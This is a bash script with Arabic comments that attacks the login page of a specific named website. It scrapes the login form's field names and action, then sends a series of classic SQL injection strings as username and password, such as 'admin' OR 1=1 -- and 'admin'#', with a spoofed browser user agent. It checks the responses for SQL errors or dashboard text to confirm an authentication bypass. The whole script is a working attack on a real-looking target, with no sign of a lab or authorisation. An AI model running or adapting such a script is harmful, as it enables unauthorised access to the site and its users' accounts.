#!/bin/bash
SITE="https://mohamed-saad-elmomaiz.com"

echo "=== 1. سحب صفحة الدخول وحفظها (بطلب مختلف) ==="
curl -s -A "Mozilla/5.0 (Linux; Android 10)" "$SITE/login.php" > login.html
echo "حجم الصفحة: $(wc -c < login.html) بايت"

echo "=== 2. استخراج حقول الفورم (أسماء الحقول) ==="
grep -oE 'name="[^"]+"' login.html | sort -u
# نبحث عن action الفورم (وين يرسل)
grep -oE 'action="[^"]+"' login.html
grep -oE 'method="[^"]+"' login.html
echo -e "\n"

echo "=== 3. إرسال ضربة SQL Injection دقيقة ==="
# نرسل البيانات بأسماء الحقول الاحتمالية (username/password) و (email/password)
RESP=$(curl -s -A "Mozilla/5.0" -X POST "$SITE/login.php" --data-urlencode "username=admin' OR 1=1 --" --data-urlencode "password=admin")
# نطبع أي رسائل خطأ أو نجاح
echo "$RESP" | grep -oE '(SQL|syntax|error|Warning|welcome|dashboard|incorrect|Invalid)[^<]*' | head -10

echo -e "\n=== 4. محاولة تجاوز المصادقة (Bypass) ==="
# نجرب عدة صيغ كلاسيكية
for payload in "admin' OR '1'='1" "admin'--" "' OR 1=1 --" "admin'#" "admin' OR 1=1#"; do
    echo "--- Payload: $payload ---"
    R=$(curl -s -A "Mozilla/5.0" -X POST "$SITE/login.php" --data-urlencode "username=$payload" --data-urlencode "password=$payload")
    echo "$R" | grep -oE '(SQL|syntax|Welcome|welcome|error|Invalid|dashboard)' | head -1
done
